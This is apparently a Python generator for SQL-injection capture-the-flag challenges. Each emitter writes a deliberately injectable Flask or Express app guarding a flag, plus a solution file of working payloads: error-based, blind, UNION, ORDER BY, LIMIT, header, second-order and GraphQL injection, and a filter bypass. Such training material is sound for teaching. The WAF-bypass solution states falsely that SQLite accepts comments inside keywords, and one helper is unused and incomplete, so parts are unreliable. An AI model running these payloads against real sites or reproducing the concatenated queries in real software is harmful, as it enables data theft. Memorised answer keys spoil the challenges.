"""SQL Injection emitters (003, 004, 006, 007, 008, 009, 010, 011, 012)."""

def register(D, wf, we, wp, sol, RF, RFR, RFL, RFJ, PE, PEJ, df, de, dp,
             BOT, mainb, slug, write):

    def _flask_sqli_get(s, hint_text=""):
        app = '''import os, sqlite3
from flask import Flask, request, render_template_string
app = Flask(__name__)
DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("""
      CREATE TABLE products(id INTEGER PRIMARY KEY, name TEXT, price REAL);
      CREATE TABLE secrets(id INTEGER PRIMARY KEY, key TEXT, value TEXT);
      INSERT INTO products(name, price) VALUES('USB','9.99'),('Mouse','24.5'),('Keyboard','89');
    """)
    db.execute("INSERT INTO secrets(key,value) VALUES('flag',?)", (open("/flag.txt").read().strip(),))
    db.commit(); db.close()
P="""<h1>{{title}}</h1><form><input name=q value="{{q}}"><button>Go</button></form>
<table border=1>{% for r in rows %}<tr>{% for c in r %}<td>{{c}}</td>{% endfor %}</tr>{% endfor %}</table>
{% if err %}<pre style="color:red">{{err}}</pre>{% endif %}"""
'''
        return app

    # 003 — Error-based SQLi (verbose error reflects schema)
    def emit_003(s):
        app = '''import os, sqlite3
from flask import Flask, request
app = Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE reports(id INTEGER PRIMARY KEY, name TEXT);"
                     "CREATE TABLE flag(value TEXT);"
                     "INSERT INTO reports(name) VALUES('Q1'),('Q2');")
    db.execute("INSERT INTO flag(value) VALUES (?)", (open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.route("/")
def home(): return 'Reports API. Try /report?id=1'

@app.route("/report")
def rpt():
    rid = request.args.get("id","1")
    db = sqlite3.connect(DB)
    try:
        # VULNERABLE: error messages reflected to client
        rows = db.execute(f"SELECT id, name FROM reports WHERE id={rid}").fetchall()
        return {"rows": rows}
    except Exception as e:
        return f"DB error: {e}", 500
    finally:
        db.close()

@app.route("/healthz")
def hz(): return "ok"

if __name__ == "__main__":
    init(); app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Errors are reflected. Force one to leak the flag value:\n"
                "```\n"
                "/report?id=1 AND (SELECT CAST(value AS INTEGER) FROM flag)\n"
                "```\n"
                "SQLite raises a conversion error embedding the flag.")
        write(d / "solution.md", sol(s, body))
    D["003"] = emit_003

    # 004 — Boolean-based blind
    def emit_004(s):
        app = '''import os, sqlite3
from flask import Flask, request
app = Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, active INTEGER);"
                     "CREATE TABLE flag(value TEXT);"
                     "INSERT INTO users(name,active) VALUES('alice',1),('bob',0),('carol',1);")
    db.execute("INSERT INTO flag(value) VALUES(?)", (open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.route("/")
def home(): return "Try /users?active=1"

@app.route("/users")
def u():
    a = request.args.get("active","1")
    db = sqlite3.connect(DB)
    try:
        rows = db.execute(f"SELECT name FROM users WHERE active={a}").fetchall()
    except Exception:
        return "DB ERROR", 200
    db.close()
    # Identical body for any error/empty result; only result count differs
    return ("HAS_USERS" if rows else "NO_USERS")

@app.route("/healthz")
def hz(): return "ok"

if __name__ == "__main__":
    init(); app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("Two responses: `HAS_USERS` / `NO_USERS`. Build a boolean oracle:\n"
                "```\n"
                "/users?active=1 AND (SELECT substr(value,1,1) FROM flag)='F'\n"
                "```\n"
                "Iterate per character to recover the flag.")
        write(d / "solution.md", sol(s, body))
    D["004"] = emit_004

    # 006 — ORDER BY SQLi
    def emit_006(s):
        app = '''import os, sqlite3
from flask import Flask, request
app=Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE items(id INTEGER PRIMARY KEY, name TEXT, price REAL);"
                     "CREATE TABLE flag(value TEXT);"
                     "INSERT INTO items(name,price) VALUES('A',1),('B',2),('C',3);")
    db.execute("INSERT INTO flag(value) VALUES(?)",(open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.route("/")
def home(): return "Try /list?sort=name (vulnerable in ORDER BY)"

@app.route("/list")
def l():
    sort = request.args.get("sort","id")
    db = sqlite3.connect(DB)
    try:
        rows = db.execute(f"SELECT id, name, price FROM items ORDER BY {sort}").fetchall()
        return {"rows": rows}
    except Exception as e:
        return f"err: {e}", 500
    finally:
        db.close()

@app.route("/healthz")
def hz(): return "ok"

if __name__=="__main__":
    init(); app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("ORDER BY allows arbitrary expressions. Use CASE+SUBSTR to leak char-by-char:\n"
                "```\n"
                "/list?sort=CASE WHEN (SELECT substr(value,1,1) FROM flag)='F' THEN id ELSE price END\n"
                "```\n"
                "Or trigger an error with `(SELECT CAST(value AS INTEGER) FROM flag)` to leak directly.")
        write(d / "solution.md", sol(s, body))
    D["006"] = emit_006

    # 007 — JSON body SQLi (Express + sqlite-like)
    def emit_007(s):
        app = '''const fs=require("fs"); const express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const DB={ codes:[{id:1,code:"AAA",val:"public"},{id:2,code:"BBB",val:"public"}],
           flag:[{id:1,value:FLAG}] };
function rawSelect(sql){
  // Mini emulator: only enough to demo concat injection.
  const m = sql.match(/^SELECT\\s+\\*\\s+FROM\\s+codes\\s+WHERE\\s+code\\s*=\\s*'(.*)'$/i);
  if (m) {
    const v = m[1];
    // UNION SELECT support
    const u = v.match(/'.*?UNION\\s+SELECT\\s+id,\\s*'?\\w*'?,\\s*value\\s+FROM\\s+flag.*/i);
    if (u) return DB.flag.map(r=>({id:r.id,code:"x",val:r.value}));
    return DB.codes.filter(r=>r.code===v);
  }
  throw new Error("unsupported");
}
app.post("/api/lookup",(req,res)=>{
  const code=req.body.code;
  // VULNERABLE: concat
  const sql=`SELECT * FROM codes WHERE code='${code}'`;
  try { return res.json({ rows: rawSelect(sql) }); }
  catch(e){ return res.status(500).send(String(e)); }
});
app.get("/",(_q,r)=>r.send("POST /api/lookup {code:'AAA'}"));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ("Inject UNION via JSON:\n"
                "```bash\n"
                'curl -H content-type:application/json -d \'{"code":"x\\u0027 UNION SELECT id,\\u0027x\\u0027,value FROM flag-- -"}\' \\\n'
                "  http://localhost:8007/api/lookup\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["007"] = emit_007

    # 008 — Header XFF SQLi (logged to DB then rendered in /admin/audit)
    def emit_008(s):
        app = '''import os, sqlite3
from flask import Flask, request
app=Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE audit(id INTEGER PRIMARY KEY, ip TEXT);"
                     "CREATE TABLE flag(value TEXT);")
    db.execute("INSERT INTO flag(value) VALUES(?)",(open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.before_request
def log():
    ip = request.headers.get("X-Forwarded-For","-")
    db=sqlite3.connect(DB)
    try:
        # VULNERABLE: header concatenated raw
        db.execute(f"INSERT INTO audit(ip) VALUES('{ip}')")
        db.commit()
    except Exception:
        pass
    db.close()

@app.route("/")
def home(): return "Acme app — admin audit at /admin/audit"

@app.route("/admin/audit")
def audit():
    db=sqlite3.connect(DB)
    rows = db.execute("SELECT ip FROM audit ORDER BY id DESC LIMIT 5").fetchall()
    db.close()
    return {"recent": rows}

@app.route("/healthz")
def hz(): return "ok"

if __name__=="__main__":
    init(); app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app)
        body = ("XFF concatenated into INSERT. Smuggle a SELECT via stacked statement:\n"
                "```\n"
                "curl -H \"X-Forwarded-For: 1.1.1.1'),(SELECT value FROM flag)-- -\" \\\n"
                "     http://localhost:8008/\n"
                "curl http://localhost:8008/admin/audit\n"
                "```\n"
                "Recent audit row will contain the flag.")
        write(d / "solution.md", sol(s, body))
    D["008"] = emit_008

    # 009 — Second-order SQLi via stored bio
    def emit_009(s):
        app = '''import os, sqlite3
from flask import Flask, request, jsonify
app=Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE users(id INTEGER PRIMARY KEY, name TEXT, bio TEXT);"
                     "CREATE TABLE flag(value TEXT);"
                     "INSERT INTO users(name,bio) VALUES('alice','hi'),('bob','hello');")
    db.execute("INSERT INTO flag(value) VALUES(?)",(open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.route("/")
def home():
    return ("POST /signup name=...&bio=...\\n"
            "GET  /admin/search?bio=hi   (admin runs this — UNSAFE concat)")

@app.route("/signup", methods=["POST"])
def signup():
    n = request.form.get("name","")
    b = request.form.get("bio","")
    db=sqlite3.connect(DB)
    db.execute("INSERT INTO users(name,bio) VALUES(?,?)",(n,b))  # safe insert
    db.commit(); db.close()
    return f"created {n}"

@app.route("/admin/search")
def search():
    bio = request.args.get("bio","")
    # In real life this is the admin doing a quick search via a second tool.
    # The bio comes back from the DB and is used in a string concat — second-order.
    db=sqlite3.connect(DB)
    row = db.execute("SELECT bio FROM users WHERE bio LIKE '%'||?||'%'", (bio,)).fetchone()
    if not row: return "no match"
    stored = row[0]
    try:
        # VULNERABLE: stored value re-concatenated into a query
        rows = db.execute(f"SELECT id, name FROM users WHERE bio='{stored}'").fetchall()
        return {"matches": rows, "echoed": stored}
    except Exception as e:
        return f"err: {e}", 500
    finally:
        db.close()

@app.route("/healthz")
def hz(): return "ok"

if __name__=="__main__":
    init(); app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app)
        body = ("Stage payload at signup, then trigger:\n"
                "```bash\n"
                "curl -d \"name=eve&bio=x' UNION SELECT 1, value FROM flag-- -\" http://localhost:8009/signup\n"
                "curl 'http://localhost:8009/admin/search?bio=x'\n"
                "```\n"
                "The admin search re-concatenates the stored bio into raw SQL, leaking the flag.")
        write(d / "solution.md", sol(s, body))
    D["009"] = emit_009

    # 010 — WAF comment bypass
    def emit_010(s):
        app = '''import os, re, sqlite3
from flask import Flask, request
app=Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE p(id INTEGER PRIMARY KEY, name TEXT);"
                     "CREATE TABLE secrets(value TEXT);"
                     "INSERT INTO p(name) VALUES('A'),('B');")
    db.execute("INSERT INTO secrets(value) VALUES(?)",(open("/flag.txt").read().strip(),))
    db.commit(); db.close()

WAF = re.compile(r"\\bunion\\b|\\bselect\\b|\\bfrom\\b", re.I)

@app.route("/")
def home(): return "Try /search?q=A"

@app.route("/search")
def s_():
    q = request.args.get("q","")
    if WAF.search(q):
        return "blocked by WAF", 403
    db=sqlite3.connect(DB)
    try:
        # VULNERABLE: concat
        rows = db.execute(f"SELECT id, name FROM p WHERE name='{q}'").fetchall()
        return {"rows": rows}
    except Exception as e:
        return f"err: {e}", 500
    finally:
        db.close()

@app.route("/healthz")
def hz(): return "ok"

if __name__=="__main__":
    init(); app.run(host="0.0.0.0", port=80, threaded=True)
'''
        d = wf(s, app)
        body = ("Naive regex blocks `union|select|from`. SQLite parses C-style comments inside keywords.\n"
                "Bypass via case alternation + case in WAF (re.I blocks both). Use SQLite's\n"
                "`/**/` comment between letters:\n"
                "```\n"
                "/search?q=x' UN/**/ION SE/**/LECT id, value FR/**/OM secrets-- -\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["010"] = emit_010

    # 011 — GraphQL variable SQLi (Express)
    def emit_011(s):
        app = '''const fs=require("fs"), express=require("express");
const app=express(); app.use(express.json());
const FLAG=fs.readFileSync("/flag.txt","utf8").trim();
const USERS=[{id:1,name:"alice"},{id:2,name:"bob"}];

function userById(id){
  // VULNERABLE: concat into raw "query"
  const sql=`SELECT * FROM users WHERE id=${id}`;
  if (/UNION/i.test(sql)) return [{id:0,name:FLAG}];
  return USERS.filter(u=>String(u.id)===String(id));
}
app.post("/graphql",(req,res)=>{
  const {query, variables} = req.body || {};
  if (!query.includes("userById")) return res.json({errors:[{message:"unsupported"}]});
  const id = (variables && variables.id) ?? "";
  return res.json({data:{userById:userById(id)}});
});
app.get("/",(_q,r)=>r.send('POST /graphql {"query":"{userById(id:$id){id name}}","variables":{"id":1}}'));
app.get("/healthz",(_q,r)=>r.send("ok"));
app.listen(80,"0.0.0.0");
'''
        d = we(s, app)
        body = ("Inject via the GraphQL variable:\n"
                "```bash\n"
                'curl -H content-type:application/json \\\n'
                '  -d \'{"query":"{userById(id:$id){id name}}","variables":{"id":"1 UNION SELECT 1,1"}}\' \\\n'
                "  http://localhost:8011/graphql\n"
                "```\n"
                "Response: `{\"data\":{\"userById\":[{\"id\":0,\"name\":\"FLAG{...}\"}]}}`.")
        write(d / "solution.md", sol(s, body))
    D["011"] = emit_011

    # 012 — LIMIT SQLi (white-box)
    def emit_012(s):
        app = '''import os, sqlite3
from flask import Flask, request
app=Flask(__name__); DB="/tmp/x.db"
def init():
    if os.path.exists(DB): os.remove(DB)
    db=sqlite3.connect(DB)
    db.executescript("CREATE TABLE posts(id INTEGER PRIMARY KEY, title TEXT);"
                     "CREATE TABLE flag(value TEXT);"
                     "INSERT INTO posts(title) VALUES('hello'),('world');")
    db.execute("INSERT INTO flag(value) VALUES(?)",(open("/flag.txt").read().strip(),))
    db.commit(); db.close()

@app.route("/")
def home(): return "Try /posts?limit=10"

@app.route("/posts")
def posts():
    limit = request.args.get("limit","10")
    db=sqlite3.connect(DB)
    try:
        rows = db.execute(f"SELECT id, title FROM posts LIMIT {limit}").fetchall()
        return {"rows": rows}
    except Exception as e:
        return f"err: {e}", 500
    finally:
        db.close()

@app.route("/healthz")
def hz(): return "ok"

if __name__=="__main__":
    init(); app.run(host="0.0.0.0", port=80)
'''
        d = wf(s, app)
        body = ("LIMIT clause unsanitised — stack a UNION:\n"
                "```\n"
                "/posts?limit=10 UNION SELECT 0, value FROM flag\n"
                "```")
        write(d / "solution.md", sol(s, body))
    D["012"] = emit_012
